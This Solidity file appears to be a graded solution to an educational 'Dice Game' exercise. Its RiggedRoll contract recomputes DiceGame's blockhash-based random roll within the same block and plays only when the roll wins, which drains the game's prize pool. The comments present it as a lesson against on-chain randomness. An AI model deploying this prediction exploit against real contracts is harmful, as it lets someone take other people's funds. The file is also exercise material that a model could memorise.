pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);

    //////////////////////
    /// State Variables //
    //////////////////////

    DiceGame public diceGame;
    uint256 public constant ROLL_COST = 0.002 ether;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    /// @notice Predict DiceGame's "random" roll and only play when it is a winner.
    /// @dev DiceGame derives the roll from data every contract in the same block can read
    ///      (previous block hash, its own address and a public nonce), so we can compute the
    ///      exact same value before calling it. This is why on-chain values like blockhash
    ///      must never be used as a source of randomness.
    function riggedRoll() external {
        uint256 available = address(this).balance;
        if (available < ROLL_COST) revert NotEnoughETH(ROLL_COST, available);

        // Same formula as DiceGame.rollTheDice(), evaluated in the same block.
        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;

        console.log("\t", "   Predicted roll:", roll);

        // DiceGame pays out when roll <= 5. Revert otherwise so we only pay gas, not the stake.
        if (roll > 5) revert NotWinningRoll(roll);

        diceGame.rollTheDice{ value: ROLL_COST }();
    }

    /// @notice Owner withdraws ETH (e.g. the prizes won) from this contract.
    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        uint256 available = address(this).balance;
        if (_amount > available) revert InsufficientBalance(_amount, available);

        (bool sent, ) = payable(_addr).call{ value: _amount }("");
        require(sent, "Failed to send Ether");
    }

    /// @notice Accept ETH (funding to play, and prizes paid by DiceGame).
    receive() external payable {}
}
